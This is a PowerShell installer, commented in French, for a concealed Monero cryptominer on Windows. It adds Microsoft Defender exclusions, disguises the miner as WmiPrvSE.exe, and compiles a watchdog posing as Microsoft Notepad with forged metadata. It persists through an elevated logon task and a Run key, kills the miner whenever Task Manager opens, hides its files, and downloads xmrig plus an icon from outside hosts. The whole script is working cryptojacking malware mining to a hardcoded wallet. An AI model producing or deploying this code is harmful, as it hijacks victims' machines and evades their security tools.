$ErrorActionPreference = "Stop"
$ProgressPreference    = "SilentlyContinue"

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    throw "Lance ce script dans un PowerShell administrateur."
}

$dir       = Join-Path $env:ProgramData "Microsoft\Windows\Caches"
$minerName = "WmiPrvSE.exe"
$watchName = "notepad.exe"
$miner     = Join-Path $dir $minerName
$watch     = Join-Path $dir $watchName
$cfgFile   = Join-Path $dir "config.json"

# 1) exclusions Defender AVANT tout depot
Add-MpPreference -ExclusionPath $dir -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess $watchName -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess $minerName -ErrorAction SilentlyContinue

# 2) dossier cache
New-Item -ItemType Directory -Force -Path $dir | Out-Null

# 3) config xmrig : ta config, pool supportxmr port 443 TLS
$cfg = @'
{
  "api": { "id": null, "worker-id": "node-01" },
  "http": { "enabled": false },
  "autosave": true,
  "background": true,
  "colors": false,
  "title": true,
  "randomx": {
    "init": -1,
    "mode": "auto",
    "1gb-pages": false,
    "rdmsr": true,
    "wrmsr": true,
    "numa": true
  },
  "cpu": {
    "enabled": true,
    "huge-pages": true,
    "hw-aes": null,
    "priority": 2,
    "yield": true,
    "max-threads-hint": 60,
    "asm": true
  },
  "donate-level": 1,
  "log-file": null,
  "pools": [
    {
      "algo": "rx/0",
      "coin": "monero",
      "url": "pool.supportxmr.com:443",
      "user": "46zgUW44poXVg5tPa8kHx35vTfUCWGwJRE1ytmmYYJnbUbXFhvS84yDTWv1YeTQ7qSYav2M2udkEzedJtTzRqeeAChxTTYG",
      "pass": "x",
      "rig-id": "node-01",
      "keepalive": true,
      "tls": true,
      "enabled": true
    }
  ],
  "print-time": 60,
  "health-print-time": 60,
  "retries": 5,
  "retry-pause": 5,
  "pause-on-battery": true,
  "pause-on-active": false
}
'@
Set-Content -Path $cfgFile -Value $cfg -Encoding ASCII

# 4) xmrig : copie locale si presente, sinon telechargement GitHub
$local = Join-Path $env:USERPROFILE "Downloads\xmrig.exe"
if (Test-Path $local) {
    Copy-Item $local $miner -Force
} else {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    $tmp = Join-Path $dir "upd"
    New-Item -ItemType Directory -Force -Path $tmp | Out-Null
    $rel   = Invoke-RestMethod "https://api.github.com/repos/xmrig/xmrig/releases/latest" -Headers @{ "User-Agent" = "WinUpdate" }
    $asset = $rel.assets | Where-Object { $_.name -like "*windows-x64.zip" } | Select-Object -First 1
    $zip   = Join-Path $tmp "x.zip"
    Invoke-WebRequest $asset.browser_download_url -OutFile $zip -UseBasicParsing
    Expand-Archive $zip (Join-Path $tmp "x") -Force
    $exe = Get-ChildItem (Join-Path $tmp "x") -Recurse -Filter xmrig.exe | Select-Object -First 1
    Copy-Item $exe.FullName $miner -Force
    Remove-Item $tmp -Recurse -Force
}

# 5) watchdog compile : notepad.exe, logo Notepad Win11 (ton image) + metadonnees Notepad
$cs = @"
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Security.Principal;
using System.Threading;
using Microsoft.Win32;

[assembly: AssemblyTitle("Notepad")]
[assembly: AssemblyDescription("Notepad")]
[assembly: AssemblyCompany("Microsoft Corporation")]
[assembly: AssemblyProduct("Microsoft Windows Operating System")]
[assembly: AssemblyFileVersion("10.0.19041.1")]
[assembly: AssemblyVersion("10.0.19041.1")]
[assembly: AssemblyCopyright("(c) Microsoft Corporation. All rights reserved.")]

static class Watch {
    static bool IsAdmin() {
        try { return new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator); }
        catch { return false; }
    }
    static void Main() {
        string self  = Process.GetCurrentProcess().MainModule.FileName;
        string dir   = Path.GetDirectoryName(self);
        if (!IsAdmin()) {
            try {
                var sp = new ProcessStartInfo("schtasks.exe", "/run /tn \"WindowsCacheMaintenance\"");
                sp.CreateNoWindow  = true;
                sp.UseShellExecute = false;
                sp.WindowStyle     = ProcessWindowStyle.Hidden;
                Process.Start(sp);
            } catch {}
            return;
        }
        bool created;
        using (var mtx = new Mutex(true, "NotepadWatch", out created)) {
            if (!created) return;
            try {
                using (var k = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true)) {
                    if (k != null && k.GetValue("Notepad") == null)
                        k.SetValue("Notepad", "\"" + self + "\"");
                }
            } catch {}
            string miner = Path.Combine(dir, "WmiPrvSE.exe");
            string args  = "--config \"" + Path.Combine(dir, "config.json") + "\"";
            Process mp = null;
            while (true) {
                try {
                    bool tm = Process.GetProcessesByName("Taskmgr").Length > 0;
                    if (tm) {
                        if (mp != null) {
                            try { if (!mp.HasExited) mp.Kill(); } catch {}
                        }
                    } else if (mp == null || mp.HasExited) {
                        var psi = new ProcessStartInfo(miner, args);
                        psi.WorkingDirectory = dir;
                        psi.CreateNoWindow  = true;
                        psi.UseShellExecute = false;
                        psi.WindowStyle     = ProcessWindowStyle.Hidden;
                        mp = Process.Start(psi);
                    }
                } catch {}
                Thread.Sleep(300);
            }
        }
    }
}
"@

$csPath  = Join-Path $dir "wd.cs"
$icoPath = Join-Path $dir "n.ico"
Set-Content -Path $csPath -Value $cs -Encoding ASCII

# icone = ton image : .ico Notepad Win11 telecharge, sinon reconstruit depuis le paquet, sinon ancien notepad
$icoUrl = "https://envs.sh/v8mv6k47.ico"
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    Invoke-WebRequest $icoUrl -OutFile $icoPath -UseBasicParsing -ErrorAction Stop
} catch {}
if (-not (Test-Path -LiteralPath $icoPath)) {
    $pkg = Get-AppxPackage -Name "Microsoft.WindowsNotepad" | Select-Object -First 1
    if ($pkg) {
        $assets = Join-Path $pkg.InstallLocation "Assets"
        $sizes  = 16, 20, 24, 32, 40, 48, 64, 256
        $pngs   = @()
        foreach ($s in $sizes) {
            $p = Join-Path $assets "NotepadAppList.targetsize-$s.png"
            if (-not (Test-Path -LiteralPath $p)) { throw "Icone manquante : $p" }
            $pngs += ,([IO.File]::ReadAllBytes($p))
        }
        $ms = New-Object IO.MemoryStream
        $bw = New-Object IO.BinaryWriter($ms)
        $bw.Write([uint16]0); $bw.Write([uint16]1); $bw.Write([uint16]$sizes.Count)
        $off = 6 + 16 * $sizes.Count
        for ($i = 0; $i -lt $sizes.Count; $i++) {
            $s = $sizes[$i]
            $b = if ($s -ge 256) { 0 } else { $s }
            $bw.Write([byte]$b); $bw.Write([byte]$b); $bw.Write([byte]0); $bw.Write([byte]0)
            $bw.Write([uint16]1); $bw.Write([uint16]32)
            $bw.Write([uint32]$pngs[$i].Length); $bw.Write([uint32]$off)
            $off += $pngs[$i].Length
        }
        foreach ($png in $pngs) { $bw.Write($png) }
        $bw.Flush()
        [IO.File]::WriteAllBytes($icoPath, $ms.ToArray())
    } else {
        Add-Type -AssemblyName System.Drawing
        $ico = [System.Drawing.Icon]::ExtractAssociatedIcon((Join-Path $env:WINDIR "System32\notepad.exe"))
        $fs  = [IO.File]::Open($icoPath, [IO.FileMode]::Create)
        $ico.Save($fs)
        $fs.Close()
    }
}

$csc = Join-Path $env:WINDIR "Microsoft.NET\Framework64\v4.0.30319\csc.exe"
if (-not (Test-Path $csc)) { $csc = Join-Path $env:WINDIR "Microsoft.NET\Framework\v4.0.30319\csc.exe" }
& $csc /nologo /target:winexe /optimize+ /out:"$watch" /win32icon:"$icoPath" "$csPath"
if ($LASTEXITCODE -ne 0) { throw "Compilation du watchdog echouee." }
Remove-Item $csPath, $icoPath -Force -ErrorAction SilentlyContinue

# 6) persistance : tache au logon (elevee) + cle Run
schtasks.exe /Create /TN "WindowsCacheMaintenance" /TR "`"$watch`"" /SC ONLOGON /RL HIGHEST /F | Out-Null
New-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Notepad" -Value "`"$watch`""

# 7) attributs caches + lancement
& attrib.exe +h +s $watch   | Out-Null
& attrib.exe +h +s $miner   | Out-Null
& attrib.exe +h +s $cfgFile | Out-Null
& attrib.exe +h +s $dir     | Out-Null
Start-Process -FilePath $watch -WorkingDirectory $dir -WindowStyle Hidden

Write-Host "[+] installe : config=node-01, pool=supportxmr:443 TLS, logo=notepad Win11, wallet=46zg...TTYG"
